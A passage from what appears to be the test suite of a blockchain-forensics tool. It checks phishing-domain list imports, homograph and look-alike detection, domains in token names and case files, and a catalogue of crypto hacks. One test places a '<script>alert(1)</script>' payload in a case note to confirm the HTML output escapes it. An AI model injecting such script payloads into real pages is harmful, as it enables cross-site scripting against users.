HEAD163[0] = 9_300_100
def short_txs172(chain, params, cache_age=3600, _tries=0, cache=True):
    r = fake163(chain, params, cache_age, _tries, cache)
    if params.get("action") == "txlist" and len(r["result"]) == int(params["offset"]):
        r = dict(r, result=r["result"][:-1])
    return r
real172b = (es163._call, tn163.TXLIST_PAGE, tn163.ROUTERS, es163.EMPTY_RETRY_WAIT)
es163._call, tn163.TXLIST_PAGE, es163.EMPTY_RETRY_WAIT = short_txs172, 10, 0
tn163.ROUTERS = []
try:
    wipe163(); calls163.clear()
    rep172 = tn163.sync(max_requests=100)
    c172 = sqlite163.connect(store163.DB_PATH)
    s172 = dict(c172.execute("SELECT tx, sender FROM tornado_senders").fetchall())
    c172.close()
    tl172 = [c for c in calls163 if c.get("action") == "txlist" and c["address"] == P163]
    check("a txlist page of 9 of 10 rows is read on from: all 25 direct depositors stored",
          rep172["stopped"] == "done" and len(s172) == 25
          and s172 == {f"0x{b:062x}00": a for b, a in direct172} and len(tl172) >= 3, str((rep172, len(s172), len(tl172))))
finally:
    es163._call, tn163.TXLIST_PAGE, tn163.ROUTERS, es163.EMPTY_RETRY_WAIT = real172b
    LOGS163[:] = saved172[0]; TXS163.clear(); TXS163.update(saved172[1]); HEAD163[0] = saved172[2]
    wipe163()

# ---------------------------------------------------------------- add-phishing-domains
section("173. Phishing domains: inputs normalise to a host, a bad config is refused and keeps the old copy, a good one replaces it (add-phishing-domains 1.2)")
import json as json173
import sqlite3 as sqlite173
from chainrecon.labels import domains as dom173, bulk as bulk173


def cfg173(blocked=None, allow=None, fuzzy=None, version=2, tolerance=1, pad=10_000):
    """A config.json shaped like MetaMask's, padded with filler domains to pass the floor."""
    b = list(blocked or []) + [f"filler{i}.example" for i in range(pad)]
    return {"version": version, "tolerance": tolerance, "fuzzylist": list(fuzzy or []),
            "whitelist": list(allow or []), "blacklist": b}


def rows173(lst):
    c = sqlite173.connect(bulk173.DB_PATH)
    try:
        return {d for (d,) in c.execute("SELECT domain FROM phishing_domains WHERE list = ?", (lst,))}
    finally:
        c.close()


n173 = dom173.normalise
check("a URL gives its host and path: scheme, userinfo, port, query and fragment dropped",
      n173("HTTPS://user@Login.Claim-X.App:8443/Airdrop/?ref=1#top")
      == {"host": "login.claim-x.app", "plain": "", "path": "airdrop"}, str(n173("HTTPS://user@Login.Claim-X.App:8443/Airdrop/?ref=1#top")))
check("a trailing dot is dropped", n173("claim-x.app.")["host"] == "claim-x.app")
check("an IDN host is kept as punycode", n173("bücher.example")["host"] == "xn--bcher-kva.example")
check("look-alike letters give a Latin form beside the typed one",
      n173("оpensea.io")["host"].startswith("xn--") and n173("оpensea.io")["plain"] == "opensea.io", str(n173("оpensea.io")))
check("underscores in labels are kept (the list has such hosts)",
      n173("coinbase_1_login.godaddysites.com")["host"] == "coinbase_1_login.godaddysites.com")
for bad173 in ("", "not a domain!", "a..b", "[::1]", "x" * 64 + ".com"):
    try:
        n173(bad173)
        check(f"{bad173[:20]!r} is refused as not a domain", False)
    except dom173.NotADomain:
        check(f"{bad173[:20]!r} is refused as not a domain", True)

good173 = dom173.parse(cfg173(["Claim-X.app", "bad.example.", "sites.google.com/view/abc/", "", 7, "a b.com"],
                              allow=["opensea.io"], fuzzy=["opensea.io"]))
check("a good config parses: hosts lower case, path entries apart, junk entries counted",
      "claim-x.app" in good173["block"] and "bad.example" in good173["block"]
      and good173["path"] == {"sites.google.com/view/abc"} and good173["skipped"] == 3
      and good173["allow"] == {"opensea.io"} and good173["fuzzy"] == {"opensea.io"} and good173["tolerance"] == 1,
      str({k: (len(v) if isinstance(v, set) else v) for k, v in good173.items()}))
check("the stored count is blocked domains and pages", dom173.store(good173, "2026-11-27") == 10_003)
check("stored metadata names the list, licence, date and tolerance",
      (dom173.stored() or {}).get("licence") == "DBAD-1.2" and dom173.stored()["imported_at"] == "2026-11-27"
      and "tolerance 1" in dom173.stored()["version"] and dom173.stored()["skipped"] == 3, str(dom173.stored()))
for why173, bad_cfg173 in (("9,999 blocked domains", cfg173(pad=9_999)),
                           ("version 3", cfg173(version=3)),
                           ("tolerance 7", cfg173(tolerance=7)),
                           ("a list instead of an object", [1, 2])):
    try:
        dom173.parse(bad_cfg173)
        check(f"a config with {why173} is refused", False)
    except ValueError as e:
        check(f"a config with {why173} is refused", True, str(e))
check("a refused config leaves the stored rows", "claim-x.app" in rows173("block"))
dom173.store(dom173.parse(cfg173(["other.example"])), "2026-11-28")
check("a new config replaces the old rows: a domain taken off the list is gone",
      "claim-x.app" not in rows173("block") and "other.example" in rows173("block")
      and rows173("path") == set() and dom173.stored()["imported_at"] == "2026-11-28")
check("the list is not an address dataset", dom173.SOURCE not in bulk173.datasets())
c173 = sqlite173.connect(bulk173.DB_PATH)
c173.execute("DROP TABLE phishing_domains")
c173.execute("DROP TABLE phishing_sources")
c173.commit()
c173.close()
dom173._reset()

section("174. update-labels downloads the phishing domain list; a failed, oversize or refused download keeps the previous copy (add-phishing-domains 1.3)")
import chainrecon.cli as cli174
from typer.testing import CliRunner as Runner174


class Resp174:
    def __init__(self, body, status=200):
        self.body, self.status = body, status
    def raise_for_status(self):
        if self.status >= 400:
            raise dom173.requests.HTTPError(f"{self.status} Server Error")
    def iter_content(self, n):
        for i in range(0, len(self.body), n):
            yield self.body[i:i + n]
    def close(self):
        pass


answer174 = {}
calls174 = []
real_get174, real_update174, real_max174 = dom173.requests.get, cli174.labels.update, dom173.MAX_BYTES


def get174(url, timeout=30, stream=False):
    calls174.append((url, stream))
    a = answer174["next"]
    if isinstance(a, Exception):
        raise a
    return a


dom173.requests.get = get174
try:
    answer174["next"] = Resp174(json173.dumps(cfg173(["claim-x.app", "sites.google.com/view/abc"])).encode())
    up174 = dom173.update()
    check("a good download is stored and reported with its count, licence and pages",
          up174[1] == 10_002 and up174[2] is None and "DBAD-1.2" in up174[3] and "1 of them are pages" in up174[3]
          and calls174 == [(dom173.URL, True)] and "claim-x.app" in rows173("block"), str(up174))
    answer174["next"] = dom173.requests.ConnectionError("unreachable")
    up174 = dom173.update()
    check("an unreachable list keeps the previous copy and says so",
          up174[1] == 0 and "unreachable" in up174[2] and "kept the previous copy (10002 blocked domains" in up174[2]
          and "claim-x.app" in rows173("block"), str(up174))
    answer174["next"] = Resp174(b"", 503)
    up174 = dom173.update()
    check("an HTTP error keeps the previous copy", "503" in (up174[2] or "") and "kept the previous copy" in up174[2], str(up174))
    dom173.MAX_BYTES = 1000
    answer174["next"] = Resp174(json173.dumps(cfg173(["big.example"])).encode())
    up174 = dom173.update()
    check("a body over the size cap is refused before it is parsed",
          "larger than" in (up174[2] or "") and "big.example" not in rows173("block"), str(up174))
    dom173.MAX_BYTES = real_max174
    answer174["next"] = Resp174(json173.dumps(cfg173(pad=500)).encode())
    up174 = dom173.update()
    check("a truncated list is refused as too short and the previous copy stays",
          "refused: too short" in (up174[2] or "") and "claim-x.app" in rows173("block"), str(up174))
    answer174["next"] = Resp174(b"<html>not json</html>")
    up174 = dom173.update()
    check("a page that is not JSON is refused", up174[1] == 0 and "kept the previous copy" in up174[2], str(up174))
    cli174.labels.update = lambda **k: []
    answer174["next"] = Resp174(json173.dumps(cfg173(["claim-x.app"])).encode())
    out174 = " ".join(Runner174().invoke(cli174.app, ["update-labels"]).output.split())
    check("update-labels prints the domain list's line", "MetaMask eth-phishing-detect — phishing domains: 10001 blocked domains" in out174, out174)
    answer174["next"] = dom173.requests.ConnectionError("down")
    out174 = " ".join(Runner174().invoke(cli174.app, ["update-labels"]).output.split())
    check("update-labels prints a failed domain download as an error line, and goes on",
          "✗ MetaMask eth-phishing-detect — phishing domains: down; kept the previous copy" in out174 and "Done." in out174, out174)
finally:
    dom173.requests.get, cli174.labels.update, dom173.MAX_BYTES = real_get174, real_update174, real_max174
    c174 = sqlite173.connect(bulk173.DB_PATH)
    c174.execute("DROP TABLE IF EXISTS phishing_domains")
    c174.execute("DROP TABLE IF EXISTS phishing_sources")
    c174.commit()
    c174.close()
    dom173._reset()

section("175. domain check answers by MetaMask's order: allowlist, blocklist with parents, pages, look-alikes; no list, old list (add-phishing-domains 2.1)")
import datetime as dt175
dom173._reset()
r175 = dom173.check("claim-x.app")
check("without a downloaded list the answer says to run update-labels",
      r175["verdict"] == "no-list" and r175["text"] == "phishing domain lists not downloaded: run chainrecon update-labels", str(r175))
dom173.store(dom173.parse(cfg173(["claim-x.app", "x.app", "sites.google.com/view/abc", "45.13.186.84"],
                                 allow=["safe.x.app", "opensea.io"], fuzzy=["opensea.io"])), "2026-11-27")
today175 = dt175.date(2026, 11, 27)


def v175(text):
    r = dom173.check(text, today=today175)
    return r["verdict"], r["matched"], r["text"]


check("a blocked domain is a known phishing domain, named with the list and its date",
      v175("claim-x.app") == ("blocked", "claim-x.app",
                              "known phishing domain (MetaMask eth-phishing-detect, downloaded 2026-11-27)"), str(v175("claim-x.app")))
check("a subdomain of a blocked domain is blocked and names the entry matched",
      v175("https://login.claim-x.app/claim")[:2] == ("blocked", "claim-x.app")
      and "matched claim-x.app" in v175("https://login.claim-x.app/claim")[2], str(v175("https://login.claim-x.app/claim")))
check("an allowlisted subdomain wins over its blocked parent", v175("safe.x.app")[:2] == ("allowlisted", "safe.x.app"))
check("and a deeper host under the allowlisted one too", v175("a.safe.x.app")[0] == "allowlisted")
check("a blocked IPv4 address answers too", v175("http://45.13.186.84:8080/")[0] == "blocked")
check("a fuzzy target that is allowlisted is allowlisted", v175("opensea.io")[0] == "allowlisted")
check("the same name under another TLD is a look-alike (distance 0 without the TLD)",
      v175("opensea.xyz") == ("lookalike", "opensea.io", "looks like opensea.io (possible impersonation; not on the list)"),
      str(v175("opensea.xyz")))
check("one letter off is a look-alike, a leading www. ignored", v175("www.opensee.io")[:2] == ("lookalike", "opensea.io"))
check("two letters off is not", v175("opensae.io")[0] == "unlisted")
check("a subdomain changes the form: login.opensea.xyz is not a look-alike", v175("login.opensea.xyz")[0] == "unlisted")
check("Cyrillic look-alike letters spelling an allowlisted site are a look-alike, said so",
      v175("оpensea.io")[0] == "lookalike" and "look-alike letters" in v175("оpensea.io")[2], str(v175("оpensea.io")))
check("Cyrillic letters spelling a blocked domain are blocked, said so",
      v175("сlaim-x.app")[0] == "blocked" and "after replacing look-alike letters" in v175("сlaim-x.app")[2], str(v175("сlaim-x.app")))
check("a path entry matches its page and pages below it",
      v175("https://sites.google.com/view/abc/home")[:2] == ("blocked-page", "sites.google.com/view/abc")
      and "known phishing page" in v175("https://sites.google.com/view/abc/home")[2])
check("a path entry does not block the bare host or a sibling page",
      v175("sites.google.com")[0] == "unlisted" and v175("sites.google.com/view/abcd")[0] == "unlisted")
check("an unlisted domain says absence is not a clean bill",
      v175("example-unknown.xyz") == ("unlisted", "", "not on the MetaMask eth-phishing-detect list (a site missing from "
                                      "it may still be phishing; ScamSniffer list not downloaded: run chainrecon "
                                      "update-labels)"), str(v175("example-unknown.xyz")))
check("a list older than 30 days says how old",
      dom173.check("claim-x.app", today=dt175.date(2026, 12, 28))["text"].endswith("; MetaMask eth-phishing-detect list is 31 days old")
      and "days old" not in dom173.check("claim-x.app", today=dt175.date(2026, 12, 27))["text"])
check("a non-domain answers not-a-domain", dom173.check("not a domain!")["verdict"] == "not-a-domain")

section("176. CLI domain check: text and JSON, offline, at most 1,000 inputs (add-phishing-domains 2.2)")
import chainrecon.cli as cli176
from typer.testing import CliRunner as Runner176
real_get176 = dom173.requests.get
real_sess176 = dom173.requests.sessions.Session.request


def no_net176(*a, **k):
    raise AssertionError("domain check made a network request")


dom173.requests.get = no_net176
dom173.requests.sessions.Session.request = no_net176
try:
    out176 = Runner176().invoke(cli176.app, ["domain", "check", "https://login.claim-x.app/x", "opensea.xyz", "example-unknown.xyz"])
    t176 = " ".join(out176.output.split())
    check("text: each input with its verdict",
          out176.exit_code == 0 and "login.claim-x.app/x known phishing domain (MetaMask eth-phishing-detect" in t176
          and "opensea.xyz looks like opensea.io" in t176 and "example-unknown.xyz not on the MetaMask" in t176, t176)
    j176 = json173.loads(Runner176().invoke(cli176.app, ["domain", "check", "claim-x.app", "--json"]).output)
    check("JSON carries the source, url, licence, download date and matched entry",
          j176["sources"][0]["title"] == "MetaMask eth-phishing-detect" and j176["sources"][0]["licence"] == "DBAD-1.2"
          and j176["sources"][0]["url"].endswith("/src/config.json") and j176["results"][0]["source"] == j176["sources"][0]["title"]
          and j176["results"][0]["verdict"] == "blocked" and j176["results"][0]["matched"] == "claim-x.app"
          and j176["results"][0]["downloaded"] == "2026-11-27", str(j176)[:300])
    many176 = Runner176().invoke(cli176.app, ["domain", "check"] + [f"d{i}.example" for i in range(1001)])
    check("1,001 inputs are refused before any lookup",
          many176.exit_code == 2 and "nothing was checked" in many176.output, many176.output[:200])
    esc176 = " ".join(Runner176().invoke(cli176.app, ["domain", "check", "[red]x[/red].example"]).output.split())
    check("an input with markup is printed as text", "[red]x[/red].example" in esc176, esc176)
finally:
    dom173.requests.get, dom173.requests.sessions.Session.request = real_get176, real_sess176

section("177. Domains in token names: link bait to a blocked domain says so; a blocked .dev domain is junk; without a list nothing changes (add-phishing-domains 3.1)")
from chainrecon import spam as spam177
dom173.store(dom173.parse(cfg173(["usdtunlock.com", "xyz-airdrop.dev", "sites.google.com/view/abc"],
                                 allow=["opensea.io"], fuzzy=["opensea.io"])), "2026-11-27")
J177 = "0x" + "77" * 20
check("link bait to a blocked domain names the list",
      spam177.verdict("eth", J177, "USDT - usdtunlock.com") ==
      "link in its name (usdtunlock.com) — known phishing domain (MetaMask eth-phishing-detect)",
      str(spam177.verdict("eth", J177, "USDT - usdtunlock.com")))
check("a blocked domain whose TLD the link pattern misses is junk, named",
      spam177.verdict("eth", J177, "claim at xyz-airdrop.dev") ==
      "link to a known phishing domain in its name (xyz-airdrop.dev, MetaMask eth-phishing-detect)",
      str(spam177.verdict("eth", J177, "claim at xyz-airdrop.dev")))
check("an unlisted domain with such a TLD is not junk by itself",
      spam177.verdict("eth", J177, "WAGMI", "wagmi-docs.dev") is None)
check("a look-alike link says what it looks like",
      spam177.verdict("eth", J177, "opensea.xyz") == "link in its name (opensea.xyz) — looks like opensea.io "
      "(possible impersonation; not on the list)", str(spam177.verdict("eth", J177, "opensea.xyz")))
check("a blocked page in a token name is junk, named",
      "known phishing page" in (spam177.verdict("eth", J177, "AIR", "sites.google.com/view/abc") or ""),
      str(spam177.verdict("eth", J177, "AIR", "sites.google.com/view/abc")))
check("a real token is never junk, whatever its name",
      spam177.verdict("eth", "0xdac17f958d2ee523a2206206994597c13d831ec7", "USDT", "usdtunlock.com") is None)
check("tokens reach the reason through chains.tokens' spam field",
      spam177.verdict("tron", "T" + "x" * 33, "usdtunlock.com") is not None)
c177 = sqlite173.connect(bulk173.DB_PATH)
c177.execute("DROP TABLE phishing_domains"); c177.execute("DROP TABLE phishing_sources"); c177.commit(); c177.close()
dom173._reset()
check("without a list: link bait keeps its old reason",
      spam177.verdict("eth", J177, "USDT - usdtunlock.com") == "link in its name (usdtunlock.com)")
check("without a list: a .dev name with a bait word gives the bait reason as before",
      spam177.verdict("eth", J177, "claim at xyz-airdrop.dev") == "bait word in its name (claim)")
check("without a list: a .dev name alone is not junk", spam177.verdict("eth", J177, "AIR", "xyz-swap.dev") is None)

section("178. Domains in case notes: case show and the case file list them with their verdict, blocked first, as text; at most 200 (add-phishing-domains 3.2)")
from chainrecon import case as case178, casefile as casefile178
import chainrecon.cli as cli178
from typer.testing import CliRunner as Runner178
from pathlib import Path as Path178
dom173.store(dom173.parse(cfg173(["claim-x.app"], allow=["opensea.io"], fuzzy=["opensea.io"])), "2026-11-27")
V178 = "0x" + "78" * 20
case178.new("phish178")
case178.add("phish178", V178, "eth", "victim", "victim also visited opensea.xyz before")
case178.note("phish178", "Victim: connected wallet at https://claim-x.app/airdrop?ref=9 then saw report.pdf; "
                         "also uses vitalik.eth and example-unknown.xyz")
dd178 = dom173.case_domains(case178.load("phish178"))
check("domains from the notes and address notes, blocked first, look-alike next; file names and ENS left out",
      [(r["domain"], r["verdict"]) for r in dd178["domains"]]
      == [("claim-x.app/airdrop", "blocked"), ("opensea.xyz", "lookalike"), ("example-unknown.xyz", "unlisted")]
      and dd178["more"] == 0 and dd178["list"] and dd178["downloaded"] == "2026-11-27", str(dd178)[:400])
check("each domain says where it was found",
      "note" in dd178["domains"][0]["found_in"][0] and dd178["domains"][1]["found_in"] == [{"address": V178}],
      str([r["found_in"] for r in dd178["domains"]]))
show178 = " ".join(Runner178().invoke(cli178.app, ["case", "show", "phish178"]).output.split())
check("case show lists the domains with their verdicts",
      "Domains in notes" in show178 and "claim-x.app/airdrop" in show178 and "known phishing domain" in show178
      and "looks like opensea.io" in show178, show178[-600:])
fd178 = casefile178.collect("phish178")
check("the case JSON carries the domains and the list's date",
      fd178["domains"]["domains"][0]["verdict"] == "blocked" and fd178["domains"]["downloaded"] == "2026-11-27")
html178 = casefile178.render_html(fd178, json173.dumps(fd178), "0" * 64, "phish178-case.json")
sect178 = html178.split("<h2>Domains in notes</h2>", 1)[-1].split("<h2>", 1)[0]
check("the HTML case file has the section, the domain as text and no link to it",
      "<h2>Domains in notes</h2>" in html178 and "claim-x.app/airdrop" in sect178 and "<a " not in sect178
      and "labels no address" in sect178, sect178[:400])
pdf178 = casefile178.render_pdf(fd178)
check("the PDF case file renders with the domains", pdf178[:4] == b"%PDF")
case178.note("phish178", "<script>alert(1)</script>.evil-x.app")
html178b = casefile178.render_html(casefile178.collect("phish178"), "{}", "0" * 64, "x.json")
check("markup next to a domain stays escaped", "<script>alert(1)</script>" not in html178b.split("<h2>How to read", 1)[0])
case178.new("many178")
for i in range(3):
    case178.note("many178", " ".join(f"site{i}-{k}.example" for k in range(20)))
c178 = case178.load("many178")
c178["notes"] += [{"at": 1, "text": " ".join(f"more{i}-{k}.example" for k in range(20))} for i in range(8)]
dd178b = dom173.case_domains(c178)
check("at most 200 domains are listed; the rest are counted", len(dd178b["domains"]) == 200 and dd178b["more"] == 20,
      str((len(dd178b["domains"]), dd178b["more"])))
c178 = sqlite173.connect(bulk173.DB_PATH)
c178.execute("DROP TABLE phishing_domains"); c178.execute("DROP TABLE phishing_sources"); c178.commit(); c178.close()
dom173._reset()
show178b = " ".join(Runner178().invoke(cli178.app, ["case", "show", "phish178"]).output.split())
check("without a list case show still lists the domains and says to download the list",
      "claim-x.app/airdrop" in show178b and "run chainrecon update-labels" in show178b, show178b[-400:])

# ---------------------------------------------------------------- add-hacks-catalogue
section("179. Hacks catalogue: the shipped file loads; a broken record stops the load naming id and field; caps; known.json incidents (add-hacks-catalogue 1.2)")
import copy as copy179
import json as json179
from chainrecon import hacks as hacks179
from pathlib import Path as Path179
cat179 = hacks179.catalogue()
check("the shipped catalogue loads, newest first, with unique ids",
      len(cat179) >= 13 and [r["date"] for r in cat179] == sorted((r["date"] for r in cat179), reverse=True)
      and len({r["id"] for r in cat179}) == len(cat179), str([r["id"] for r in cat179]))
hacks179.validate(json179.loads(hacks179.PATH.read_text(encoding="utf-8")), eip55=True)
n179 = sum(len(v) for r in cat179 for b in r.get("addresses", []) for k, v in b.items() if k not in ("source", "role"))
check("every shipped incident has a primary source, and its address lists pass their checksums (EIP-55 included)",
      all(any(s["kind"] in hacks179.PRIMARY_KINDS for s in r["sources"]) for r in cat179) and n179 >= 967, str(n179))
check("an incident is found by id, by name in any case, or by victim",
      hacks179.find("bybit-2025")["id"] == "bybit-2025" and hacks179.find("BYBIT")["id"] == "bybit-2025"
      and hacks179.find("Mt Gox")["id"] == "mt-gox-2011")
try:
    hacks179.find("no-such-heist"); miss179 = ""
except LookupError as e:
    miss179 = str(e)
check("an unknown incident names the list command", "hacks list" in miss179, miss179)
GOOD179 = {"id": "x-2024", "name": "X", "date": "2024-05", "victim": {"name": "X", "kind": "exchange"},
           "chains": ["eth"], "how": "Funds were taken.", "checked": "2026-11-27",
           "sources": [{"title": "Notice", "url": "https://example.gov/n", "kind": "law-enforcement"}],
           "names": ["x exploiter"],
           "addresses": [{"source": "https://example.gov/n", "role": "held funds",
                          "eth": ["0x51E9d833Ecae4E8D9D8Be17300AEE6D3398C135D"]}]}


def bad179(change, ids=frozenset()):
    rec = copy179.deepcopy(GOOD179)
    change(rec)
    try:
        hacks179.validate([rec], curated_ids=set(ids), eip55=True)
        return None
    except hacks179.CatalogueError as e:
        return (e.rec_id, e.field, str(e))


check("a well-formed record passes", hacks179.validate([copy179.deepcopy(GOOD179)], curated_ids=set()) is not None)
r179 = bad179(lambda r: r.update(sources=[{"title": "Blog", "url": "https://x.io/a", "kind": "research"}]))
check("a record whose only source is research stops the load, naming the id and sources",
      r179 and r179[:2] == ("x-2024", "sources"), str(r179))
r179 = bad179(lambda r: r["sources"][0].pop("kind"))
check("a source without its kind stops the load", r179 and r179[1] == "sources", str(r179))
r179 = bad179(lambda r: r["victim"].update(entity="cr:nobody"), ids={"cr:binance"})
check("an unknown curated entity stops the load", r179 and r179[1] == "victim.entity", str(r179))
check("a GraphSense entity id is accepted without the labels database",
      bad179(lambda r: r["victim"].update(entity="binance")) is None)
r179 = bad179(lambda r: r.update(date="2024-13-01"))
check("a bad date stops the load", r179 and r179[1] == "date", str(r179))
r179 = bad179(lambda r: r.update(date="2023-05"))
check("a date whose year differs from the id stops the load", r179 and r179[1] == "date", str(r179))
check("year-only and month dates are accepted", bad179(lambda r: r.update(date="2024")) is None)
r179 = bad179(lambda r: r["addresses"][0].update(eth=["0x51e9D833Ecae4E8D9D8Be17300AEE6D3398C135D"]))
check("keccak-256 matches the known empty-input hash; EIP-55 spells a known address",
      addresses.keccak256(b"").hex() == "c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470"
      and addresses.eip55("0x51e9d833ecae4e8d9d8be17300aee6d3398c135d") == "0x51E9d833Ecae4E8D9D8Be17300AEE6D3398C135D")
check("an address whose EIP-55 checksum is wrong stops the strict load", r179 and r179[1] == "addresses"
      and "0x51e9D833" in r179[2], str(r179))
r179 = bad179(lambda r: r["addresses"][0].update(btc=["bc1qxrxujwxfnvz040jw76d26zhjdg5jura7hs968t"]))
check("an address on a chain the record does not name stops the load", r179 and r179[1] == "addresses", str(r179))
r179 = bad179(lambda r: r.update(chains=["eth", "btc"]) or r["addresses"][0].update(
    btc=["bc1qxrxujwxfnvz040jw76d26zhjdg5jura7hs968t"]))
check("a mistyped bech32 address stops the load", r179 and r179[1] == "addresses", str(r179))
r179 = bad179(lambda r: r.update(names=["exploiter"]))
check("a one-word alias is refused", r179 and r179[1] == "names", str(r179))
r179 = bad179(lambda r: r.update(attribution={"actor": "DPRK", "url": "https://example.gov/n"}))
check("an attribution that does not say who made it is refused", r179 and r179[1] == "attribution", str(r179))
r179 = bad179(lambda r: r.update(loss={"stated": "$5 m", "source": "https://example.gov/n", "usd": -5}))
check("a negative loss is refused", r179 and r179[1] == "loss.usd", str(r179))
two179 = copy179.deepcopy(GOOD179)
try:
    hacks179.validate([copy179.deepcopy(GOOD179), two179], curated_ids=set()); dup179 = None
except hacks179.CatalogueError as e:
    dup179 = (e.rec_id, e.field)
check("a duplicate id stops the load", dup179 == ("x-2024", "id"), str(dup179))
other179 = copy179.deepcopy(GOOD179)
other179.update(id="y-2024", names=["x exploiter wallet"])
try:
    hacks179.validate([copy179.deepcopy(GOOD179), other179], curated_ids=set()); pre179 = None
except hacks179.CatalogueError as e:
    pre179 = (e.rec_id, e.field)
check("two incidents may share the start of an alias (links that fit both are ambiguous, section 180)", pre179 is None, str(pre179))
many179 = []
for i in range(1001):
    rec = copy179.deepcopy(GOOD179); rec["id"] = f"x{i}-2024"; rec.pop("names"); many179.append(rec)
try:
    hacks179.validate(many179, curated_ids=set()); cap179 = ""
except hacks179.CatalogueError as e:
    cap179 = str(e)
check("1,001 records are refused", "1001 records" in cap179 or "1,001" in cap179, cap179)
big179 = Path179(tempfile.mkdtemp()) / "hacks.json"
big179.write_text(" " * (hacks179.MAX_BYTES + 1) + "[]")
old179 = hacks179.PATH
hacks179.PATH = big179; hacks179._reset()
try:
    hacks179.catalogue(); size179 = ""
except hacks179.CatalogueError as e:
    size179 = str(e)
hacks179.PATH = old179; hacks179._reset()
check("a catalogue file above 2 MB is refused", "more than" in size179, size179)
seed179 = json179.loads((Path179(hacks179.__file__).parent / "labels" / "known.json").read_text(encoding="utf-8"))
tagged179 = {a: v for a, v in seed179.items() if isinstance(v, dict) and "incident" in v}
check("known.json entries that name an incident name one in the catalogue",
      hacks179.check_known(seed179) == [] and len(tagged179) >= 8, str(hacks179.check_known(seed179)))
check("an unknown incident in a known.json entry is reported",
      hacks179.check_known({"0xabc": {"name": "x", "incident": "nope-2020"}}) == ["0xabc: unknown incident 'nope-2020'"])
check("tagged known.json entries keep their label: the incident adds a field, nothing else",
      all(v.get("type") in ("scam", "sanctioned") for v in tagged179.values()))

section("180. Incident addresses: cited from the catalogue and known.json, linked by name from hack labels on the incident's chains; ambiguous, other chains, other types, FBI rows and hidden rows are not linked (add-hacks-catalogue 2.1)")
from chainrecon.labels import bulk as bulk180, labels as labels180
import sqlite3 as sqlite180
X180, A1, A2, A3, A4, A5, A6, A7 = ["0x" + f"{i:02x}" * 20 for i in range(0x81, 0x89)]
CAT180 = [
    dict(copy179.deepcopy(GOOD179), id="alpha-2024", name="Alpha bridge", names=["alpha bridge exploiter"],
         addresses=[{"source": "https://example.gov/n", "role": "held funds", "eth": [X180]}]),
    dict(copy179.deepcopy(GOOD179), id="beta-2024", name="Beta", names=["alpha bridge exploiter 9"], addresses=[]),
    dict(copy179.deepcopy(GOOD179), id="gamma-2023", date="2023", name="Gamma", chains=[], names=["gamma hacker"],
         addresses=[]),
]
dir180 = Path179(tempfile.mkdtemp())
(dir180 / "hacks.json").write_text(json179.dumps(CAT180))
old180 = hacks179.PATH
hacks179.PATH = dir180 / "hacks.json"; hacks179._reset()


def row180(key, name, chain="eth", category="hack", typ="scam"):
    return {"key": key, "chain": chain, "name": name, "type": typ, "category": category, "upstream": "",
            "licence": "test", "imported_at": "2026-11-27", "lastmod": "", "confidence": "", "strength": 2,
            "kind": "", "actor": ""}


meta180 = {"source": "fixture", "source_kind": "research", "url": "", "licence": "test", "imported_at": "2026-11-27"}
bulk180.replace_dataset(dict(meta180, dataset="fx-hack180", title="hack fixture"), [
    row180(A1, "Alpha Bridge Exploiter 3"), row180(A2, "Alpha Bridge Exploiter 4", chain="bsc"),
    row180(A3, "Alpha Bridge Exploiter 9"), row180(A4, "Alpha Bridge Exploiter Hot", category="exchange", typ="exchange"),
    row180(A5, "Gamma Hacker 1", chain="btc"), row180(A6, "Alpha Bridge Exploiter 5"),
    row180(X180, "Alpha Bridge Exploiter 1")])
bulk180.replace_dataset(dict(meta180, dataset="os-us_fbi_lazarus_crypto", title="FBI fixture"),
                        [row180(A7, "Alpha Bridge Exploiter 8")])
bulk180._reset()
bulk180.hide(A6, "fx-hack180", "test")
tables180 = {r[0] for r in sqlite180.connect(bulk180.DB_PATH).execute("SELECT name FROM sqlite_master")}
ad180 = hacks179.addresses("alpha-2024")
check("the catalogue's own address is cited with its source and role",
      [(r["address"], r["link"], r["via"]) for r in ad180["cited"]] == [(X180, "cited", "catalogue")]
      and ad180["cited"][0]["source"] == "https://example.gov/n", str(ad180["cited"]))
check("a hack label whose name starts with the alias, on the incident's chain, is linked by name with its dataset and name",
      [(r["address"], r["via"], r["upstream_name"]) for r in ad180["linked"]] == [(A1, "fx-hack180", "Alpha Bridge Exploiter 3")],
      str(ad180["linked"]))
check("a name fitting two incidents is linked to neither and counted", ad180["ambiguous"] == 1
      and not hacks179.addresses("beta-2024")["linked"] and hacks179.addresses("beta-2024")["ambiguous"] == 1,
      str((ad180["ambiguous"], hacks179.addresses("beta-2024"))))
check("not linked: another chain, a label not typed as a hack, an FBI row, a hidden row, an already cited address",
      not {A2, A4, A7, A6, X180} & {r["address"] for r in ad180["linked"]})
check("a record naming no chain links on any chain",
      [r["address"] for r in hacks179.addresses("gamma-2023")["linked"]] == [A5])
fa180 = hacks179.for_address(X180)
check("for_address: a cited address answers with its incident and link kind",
      [(r["incident"], r["link"]) for r in fa180] == [("alpha-2024", "cited")], str(fa180))
check("for_address: a name-linked address answers with the dataset and upstream name",
      [(r["incident"], r["link"], r["upstream_name"]) for r in hacks179.for_address(A1)]
      == [("alpha-2024", "name", "Alpha Bridge Exploiter 3")])
check("for_address: ambiguous, other-chain, FBI and hidden addresses belong to no incident",
      all(hacks179.for_address(a) == [] for a in (A3, A2, A7, A6, "0x" + "99" * 20)))
check("name links are computed, not stored: no new table in the labels database and the catalogue file unchanged",
      {r[0] for r in sqlite180.connect(bulk180.DB_PATH).execute("SELECT name FROM sqlite_master")} == tables180
      and json179.loads((dir180 / "hacks.json").read_text()) == CAT180)
hacks179.PATH = old180; hacks179._reset()
check("the shipped catalogue's known.json citation answers for the Ronin exploiter",
      [(r["incident"], r["via"]) for r in hacks179.for_address("0x098B716B8Aaf21512996dC57EB0615e2383E2f96")]
      == [("ronin-2022", "known.json")])
check("a known.json citation with no chain takes the incident's only chain (add-hacks-catalogue 4.1)",
      [r["chain"] for r in hacks179.for_address("0x098B716B8Aaf21512996dC57EB0615e2383E2f96")] == ["eth"])
check("the shipped Bybit record cites the 51 FBI addresses", len(hacks179.addresses("bybit-2025")["cited"]) == 51)
bulk180.unhide(A6)
for ds180 in ("fx-hack180", "os-us_fbi_lazarus_crypto"):
    bulk180.drop_dataset(ds180)
bulk180._reset()

section("181. CLI hacks list and hacks show: text and JSON, filters, name lookup in any case, 1,000-row cap, no network (add-hacks-catalogue 2.2)")
import chainrecon.cli as cli181
import requests as requests181
from typer.testing import CliRunner as Runner181
CAT181 = [
